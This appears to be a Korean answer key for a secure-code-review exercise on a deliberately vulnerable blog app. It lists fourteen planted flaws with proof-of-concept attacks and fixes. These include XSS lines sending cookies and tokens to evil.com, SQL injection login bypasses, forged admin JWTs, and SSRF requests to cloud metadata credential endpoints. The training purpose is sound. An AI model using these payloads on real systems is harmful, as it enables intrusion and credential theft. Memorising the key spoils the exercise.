# 보안 취약점 정답지 (Answer Key)

> **이 문서는 코드 리뷰어를 위한 정답지입니다.**
> 실제 보안 리뷰를 수행한 뒤 확인하세요.

---

## 취약점 목록 요약

| # | 취약점 | 난이도 | 파일 |
|---|--------|--------|------|
| 1 | 하드코딩된 JWT 시크릿 | 🟢 Easy | `backend/src/middleware/auth.ts` |
| 2 | 평문 패스워드 저장 | 🟢 Easy | `backend/src/database.ts`, `routes/auth.ts` |
| 3 | SQL Injection (로그인) | 🟢 Easy | `backend/src/routes/auth.ts` |
| 4 | 인증 없는 사용자 목록 노출 | 🟡 Medium | `backend/src/routes/auth.ts` |
| 5 | Stored XSS | 🟡 Medium | `backend/src/routes/posts.ts` |
| 6 | XSS via dangerouslySetInnerHTML | 🟡 Medium | `frontend/src/app/page.tsx`, `posts/[id]/page.tsx` |
| 7 | IDOR (게시글 접근 및 삭제) | 🟡 Medium | `backend/src/routes/posts.ts` |
| 8 | JWT 토큰 localStorage 저장 | 🟡 Medium | `frontend/src/lib/api.ts` |
| 9 | Mass Assignment (권한 상승) | 🔴 Hard | `backend/src/routes/auth.ts` |
| 10 | Second-order SQL Injection | 🔴 Hard | `backend/src/routes/posts.ts` |
| 11 | ReDoS (정규식 DoS) | 🔴 Hard | `backend/src/routes/auth.ts` |
| 12 | SSRF (서버사이드 요청 위조) | 🔴 Hard | `backend/src/routes/links.ts` |
| 13 | Open Redirect | 🔴 Hard | `frontend/src/app/login/page.tsx` |
| 14 | JWT 알고리즘 미검증 | 🔴 Hard | `backend/src/middleware/auth.ts` |

---

## 🟢 Easy — 초급 수준

### 1. 하드코딩된 JWT 시크릿

**파일:** `backend/src/middleware/auth.ts:5`

```typescript
export const JWT_SECRET = process.env.JWT_SECRET || "secret123";
```

**문제:**
환경변수가 설정되지 않을 때 `"secret123"` 이라는 취약한 시크릿을 폴백으로 사용한다.
배포 환경에서 `JWT_SECRET` 환경변수를 설정하지 않으면 공격자가 이 시크릿으로 임의의 JWT를 서명할 수 있다.

**PoC:**
```bash
# "secret123"으로 admin 토큰 직접 생성
node -e "const jwt = require('jsonwebtoken'); console.log(jwt.sign({id:1,username:'admin',role:'admin'}, 'secret123'))"
```

**수정 방법:**
- 강력한 랜덤 시크릿 사용 (최소 256비트)
- 환경변수 없으면 서버 시작 자체를 실패시킬 것
```typescript
const JWT_SECRET = process.env.JWT_SECRET;
if (!JWT_SECRET) throw new Error("JWT_SECRET environment variable is required");
```

---

### 2. 평문 패스워드 저장

**파일:** `backend/src/database.ts:49-53`, `backend/src/routes/auth.ts:47`

```typescript
// database.ts — 시드 데이터
('admin', 'admin123', 'admin@devblog.local', 'admin'),

// routes/auth.ts — 회원가입 시 해싱 없음
.run(userData); // password 필드가 그대로 DB에 저장됨
```

**문제:**
패스워드가 해싱 없이 DB에 평문으로 저장된다.
DB가 유출되면 모든 사용자의 패스워드가 즉시 노출된다.

**수정 방법:**
```typescript
import bcrypt from "bcrypt";
const hashedPassword = await bcrypt.hash(password, 12);
```

---

### 3. SQL Injection (로그인)

**파일:** `backend/src/routes/auth.ts:35`

```typescript
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

**문제:**
사용자 입력을 SQL 쿼리에 직접 문자열 연결한다.

**PoC:**
```
username: ' OR '1'='1'--
password: anything

→ 실행 쿼리: SELECT * FROM users WHERE username = '' OR '1'='1'--' AND password = 'anything'
→ 결과: 첫 번째 사용자(admin)로 로그인 성공
```

에러 발생 시 `debug.query` 필드로 실행된 SQL이 응답에 포함되는 추가 정보 누출도 존재한다.

**수정 방법:**
```typescript
const user = db.prepare(
  "SELECT * FROM users WHERE username = ? AND password = ?"
).get(username, hashedPassword);
```

---

## 🟡 Medium — 중급 수준

### 4. 인증 없는 사용자 목록 노출

**파일:** `backend/src/routes/auth.ts:57-60`

```typescript
router.get("/users", (_req: Request, res: Response) => {
  const users = db.prepare("SELECT * FROM users").all();
  return res.json(users); // password 컬럼 포함
});
```

**문제:**
- 인증 없이 누구나 전체 사용자 목록을 조회할 수 있다.
- `password` 컬럼 포함 전체 row를 반환한다.
- 브라우저에서 `/admin` 페이지를 열면 로그인 없이도 모든 패스워드가 보인다.

**수정 방법:**
```typescript
router.get("/users", verifyToken, requireAdmin, (_req, res) => {
  const users = db.prepare("SELECT id, username, email, role, created_at FROM users").all();
  return res.json(users);
});
```

---

### 5. Stored XSS

**파일:** `backend/src/routes/posts.ts:60-67`

```typescript
const result = db.prepare(
  "INSERT INTO posts (user_id, title, content, is_private) VALUES (?, ?, ?, ?)"
).run(req.user!.id, title, content, is_private ? 1 : 0);
```

**문제:**
`content` 필드에 대한 HTML 이스케이프나 sanitize 없이 DB에 저장된다.
공격자가 `<script>` 태그를 포함한 게시글을 작성하면 모든 방문자에게 스크립트가 실행된다.

**PoC:**
```
content: <script>fetch('https://evil.com/steal?c='+document.cookie)</script>
```

취약점 #6 (dangerouslySetInnerHTML)과 결합하면 완성된 Stored XSS 공격이 된다.

---

### 6. XSS via dangerouslySetInnerHTML

**파일:** `frontend/src/app/page.tsx:58`, `frontend/src/app/posts/[id]/page.tsx:29`

```tsx
<div dangerouslySetInnerHTML={{ __html: post.content }} />
```

**문제:**
서버에서 받은 `content`를 그대로 HTML로 렌더링한다.
React는 기본적으로 XSS를 방지하지만, `dangerouslySetInnerHTML`은 이 보호를 명시적으로 우회한다.

**수정 방법:**
DOMPurify 같은 라이브러리로 렌더링 전 sanitize:
```tsx
import DOMPurify from "dompurify";
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(post.content) }} />
```

---

### 7. IDOR (Insecure Direct Object Reference)

**파일:** `backend/src/routes/posts.ts:41-47`, `74-77`

```typescript
// 조회: is_private 및 user_id 소유권 검사 없음
router.get("/:id", verifyToken, (req, res) => {
  const post = db.prepare("SELECT * FROM posts WHERE id = ?").get(req.params.id);
  ...
});

// 삭제: 소유권 검사 없음
router.delete("/:id", verifyToken, (req, res) => {
  db.prepare("DELETE FROM posts WHERE id = ?").run(req.params.id);
});
```

**문제:**
- 로그인한 사용자라면 누구나 다른 사람의 `is_private = 1` 게시글을 ID로 직접 조회 가능
- 누구나 다른 사람의 게시글을 삭제 가능

**PoC:**
```bash
# alice로 로그인 후 admin의 private 게시글(id=2) 접근
curl -H "Authorization: Bearer <alice_token>" http://localhost:4000/api/posts/2
# → DB credentials가 담긴 private 게시글 반환
```

**수정 방법:**
```typescript
if (post.is_private && post.user_id !== req.user!.id && req.user!.role !== "admin") {
  return res.status(403).json({ error: "Forbidden" });
}
```

---

### 8. JWT 토큰 localStorage 저장

**파일:** `frontend/src/lib/api.ts:7`, `frontend/src/app/login/page.tsx:25`

```typescript
// api.ts
return localStorage.getItem("token");

// login/page.tsx
localStorage.setItem("token", data.token);
localStorage.setItem("user", JSON.stringify(data.user));
```

**문제:**
XSS 취약점(#5, #6)이 존재하는 상황에서 localStorage의 토큰은 `document.cookie`와 달리 `HttpOnly` 설정이 불가능하여 스크립트로 즉시 탈취 가능하다.

**PoC:**
```javascript
// XSS를 통해 삽입된 스크립트
fetch("https://evil.com/steal?token=" + localStorage.getItem("token"))
```

**수정 방법:**
- 토큰을 `HttpOnly; Secure; SameSite=Strict` 쿠키에 저장
- `localStorage`에는 민감 정보를 절대 저장하지 않을 것

---

## 🔴 Hard — 고급 수준

### 9. Mass Assignment (권한 상승)

**파일:** `backend/src/routes/auth.ts:24-26`

```typescript
const defaults = { role: "user" };
const userData = { ...defaults, ...req.body };
```

**문제:**
개발자는 기본값으로 `role: "user"`를 설정하려 했지만, `...req.body`가 뒤에 오기 때문에 클라이언트가 전송한 `role` 값이 기본값을 덮어쓴다.

이 취약점이 어려운 이유:
- 코드가 "방어적으로 보임" — 기본값을 설정하는 패턴처럼 보인다.
- TypeScript가 오류를 잡아주지 않는다.
- 정상 요청에서는 문제가 없어 테스트로 발견하기 어렵다.

**PoC:**
```bash
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"pw","email":"h@h.com","role":"admin"}'

# 결과: role이 admin인 계정 생성 성공
```

**수정 방법:**
기본값을 spread 뒤에 배치하거나 명시적으로 허용 필드만 추출:
```typescript
// spread 순서를 바꾸거나
const userData = { ...req.body, role: "user" }; // role은 항상 user로 고정

// 또는 허용 필드만 명시적으로 추출
const { username, password, email } = req.body;
const userData = { username, password, email, role: "user" };
```

---

### 10. Second-order SQL Injection

**파일:** `backend/src/routes/posts.ts:51-59`

```typescript
router.get("/mine", verifyToken, (req, res) => {
  const username = req.user!.username;

  const posts = db.prepare(
    `SELECT p.* FROM posts p
     INNER JOIN users u ON p.user_id = u.id
     WHERE u.username = '${username}'
     ORDER BY p.created_at DESC`
  ).all();
  ...
});
```

**문제:**
"Second-order"란 악성 페이로드가 저장 시점에는 안전하게 처리되지만, 나중에 다른 맥락에서 재사용될 때 공격이 실행되는 패턴이다.

이 취약점이 어려운 이유:
- 회원가입(`/register`)은 parameterized query를 정상적으로 사용한다 → "안전해 보임"
- JWT 토큰은 서버가 서명한 값이므로 "신뢰할 수 있다"고 착각하기 쉽다.
- 하지만 JWT 페이로드의 `username`은 공격자가 등록 시 심어둔 SQL 페이로드다.

**공격 흐름:**
```
1. 회원가입: username = "alice' OR '1'='1'--"
   → DB에 parameterized query로 안전하게 저장됨

2. 로그인 → JWT 발급: { username: "alice' OR '1'='1'--" }

3. GET /api/posts/mine 호출
   → 실행 쿼리:
   SELECT p.* FROM posts p INNER JOIN users u ON p.user_id = u.id
   WHERE u.username = 'alice' OR '1'='1'--'

   → 모든 게시글(private 포함) 반환!
```

**수정 방법:**
JWT 페이로드의 값도 외부 입력과 동일하게 취급하고 parameterized query 사용:
```typescript
const posts = db.prepare(
  "SELECT p.* FROM posts p INNER JOIN users u ON p.user_id = u.id WHERE u.username = ?"
).all(username);
```

---

### 11. ReDoS (Regular Expression Denial of Service)

**파일:** `backend/src/routes/auth.ts:8-10`

```typescript
function isValidUsername(username: string): boolean {
  return /^(\w+\s?)*$/.test(username) && username.length <= 30;
}
```

**문제:**
`^(\w+\s?)*$` 패턴은 **중첩 양화자(nested quantifiers)** 를 가진다.
`\w+`(1개 이상) 과 `(\s?)*`(0회 이상) 의 중첩으로 인해, 매칭에 실패하는 특정 입력에 대해 백트래킹이 지수적으로 증가한다.

이 취약점이 어려운 이유:
- 정규식이 기능적으로 "올바르게 작동"한다 — 정상 입력에선 문제없다.
- 유닛 테스트로 잡아내기 매우 어렵다.
- Node.js는 싱글 스레드이므로 단 하나의 요청으로 전체 서버를 블로킹할 수 있다.

**PoC:**
```bash
# 서버를 수 초~수십 초 블로킹하는 요청
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"aaaaaaaaaaaaaaaaaaaaaaaaa ","password":"pw"}'
#                                           ^^ 마지막 공백이 핵심
```

입력 `"aaa...aaa "` (25개 a + 공백) 에서 정규식 엔진은 그룹 `(\w+\s?)`을 몇 개로 나눌지 결정하기 위해 2^25개 조합을 시도한다.

**수정 방법:**
단순하고 안전한 정규식으로 교체:
```typescript
function isValidUsername(username: string): boolean {
  return /^[a-zA-Z0-9_]{3,30}$/.test(username);
}
```

---

### 12. SSRF (Server-Side Request Forgery)

**파일:** `backend/src/routes/links.ts:22-24`

```typescript
const response = await fetch(url, {
  headers: { "User-Agent": "DevBlog/1.0 Link Preview Bot" },
  signal: AbortSignal.timeout(5000),
});
```

**문제:**
사용자가 제공한 URL을 서버에서 그대로 fetch한다. 이를 통해 공격자는 서버가 외부에서 접근할 수 없는 내부 리소스를 대신 요청하게 만들 수 있다.

이 취약점이 어려운 이유:
- URL preview는 흔한 정상적인 기능이다 (Slack, Discord, Notion 모두 구현).
- `https://` 체크를 해도 DNS rebinding으로 우회 가능하다.
- 클라우드 환경(AWS, GCP, Azure)에서는 메타데이터 서버 접근으로 이어져 심각도가 매우 높다.

**PoC:**
```bash
# 내부 API 엔드포인트 접근 (인증 없이 모든 유저 정보 획득)
curl -X POST http://localhost:4000/api/links/preview \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <token>" \
  -d '{"url":"http://localhost:4000/api/auth/users"}'

# AWS EC2 환경: IAM 자격증명 탈취
# {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}

# GCP 환경: 서비스 계정 토큰 탈취
# {"url":"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"}
```

**수정 방법:**
URL 검증 레이어 추가:
```typescript
function isSafeUrl(url: string): boolean {
  const parsed = new URL(url);
  // 허용 프로토콜 화이트리스트
  if (!["http:", "https:"].includes(parsed.protocol)) return false;
  // 내부 IP 차단
  const hostname = parsed.hostname;
  if (/^(localhost|127\.|10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|169\.254\.)/.test(hostname)) return false;
  return true;
}
```

---

### 13. Open Redirect

**파일:** `frontend/src/app/login/page.tsx:28-30`

```typescript
const params = new URLSearchParams(window.location.search);
const returnUrl = params.get("returnUrl") || "/";
window.location.href = returnUrl;
```

**문제:**
로그인 후 `returnUrl` 파라미터를 검증 없이 사용한다.
공격자가 피싱 링크를 만들어 사용자를 악성 사이트로 유도할 수 있다.

이 취약점이 어려운 이유:
- "로그인 후 원래 페이지로 돌아가기"는 매우 흔한 UX 패턴이다.
- 개발자가 보안보다 편의성을 우선하여 검증을 생략하는 경우가 많다.
- 일반 코드 리뷰에서 기능상 정상으로 보여 지나치기 쉽다.
- OAuth 플로우와 결합하면 토큰 탈취 공격으로 발전할 수 있다.

**PoC:**
```
피싱 링크: https://devblog.example.com/login?returnUrl=https://evil.com/fake-login

1. 사용자가 정상 도메인 URL을 클릭
2. 진짜 DevBlog에서 로그인
3. 로그인 성공 후 evil.com으로 자동 리다이렉트
4. evil.com에서 "세션이 만료되었습니다. 다시 로그인해주세요"로 크리덴셜 재수집
```

**수정 방법:**
상대 경로만 허용:
```typescript
const returnUrl = params.get("returnUrl") || "/";
// 절대 URL(외부 도메인)인지 확인
const safeUrl = returnUrl.startsWith("/") && !returnUrl.startsWith("//")
  ? returnUrl
  : "/";
window.location.href = safeUrl;
```

---

### 14. JWT 알고리즘 미검증

**파일:** `backend/src/middleware/auth.ts:14`

```typescript
const payload = jwt.verify(token, JWT_SECRET) as JwtPayload;
// algorithms 옵션 없음
```

**문제:**
`jsonwebtoken` 라이브러리의 `verify()`를 `algorithms` 옵션 없이 호출한다.

이 취약점이 어려운 이유:
- 코드가 완전히 정상으로 보이며, 대부분의 JWT 튜토리얼에서 이렇게 쓴다.
- 현재 jsonwebtoken 9.x는 `alg:none` 자체는 기본 차단한다.
- 하지만 `algorithms` 미지정은 **RS256/HS256 알고리즘 혼용 공격** 에 취약하다:
  - 서버가 나중에 RS256(비대칭키)으로 전환할 때, 공격자가 공개키를 HS256 시크릿으로 사용하여 임의 토큰 생성 가능
  - 의존하는 라이브러리를 구버전으로 다운그레이드하면 즉시 `alg:none` 공격 가능
- 보안 감사 기준에서는 이를 잠재적 취약점으로 분류한다.

**수정 방법:**
알고리즘을 명시적으로 지정:
```typescript
const payload = jwt.verify(token, JWT_SECRET, {
  algorithms: ["HS256"],
}) as JwtPayload;
```

---

## 추가 발견 포인트 (보너스)

코드 리뷰 시 추가로 지적할 수 있는 항목들:

| 항목 | 파일 | 설명 |
|------|------|------|
| 파일 업로드 타입 검증 없음 | `routes/files.ts` | 확장자/MIME 타입 무관하게 업로드 허용 |
| Command Injection | `routes/files.ts:exec()` | 파일명이 shell 명령에 직접 전달됨 |
| Path Traversal | `routes/files.ts:download` | `../` 포함 경로로 임의 파일 다운로드 가능 |
| 업로드 경로 노출 | `routes/files.ts` | 응답에 서버 절대 경로 포함 |
| X-Powered-By 헤더 | `server.ts` | Express 기술스택 노출 (helmet 미사용) |
| 보안 헤더 미설정 | `server.ts` | HSTS, CSP, X-Frame-Options 없음 |
| Rate limiting 없음 | `server.ts` | 로그인 브루트포스 가능 |
| CORS wildcard | `server.ts` | `origin: "*"` + `credentials: true` 조합 |
| 토큰 만료 없음 | `routes/auth.ts` | `jwt.sign()` 에 `expiresIn` 옵션 없음 |
| 에러에 쿼리 노출 | `routes/auth.ts` | SQL 에러 시 실행된 쿼리가 응답에 포함 |
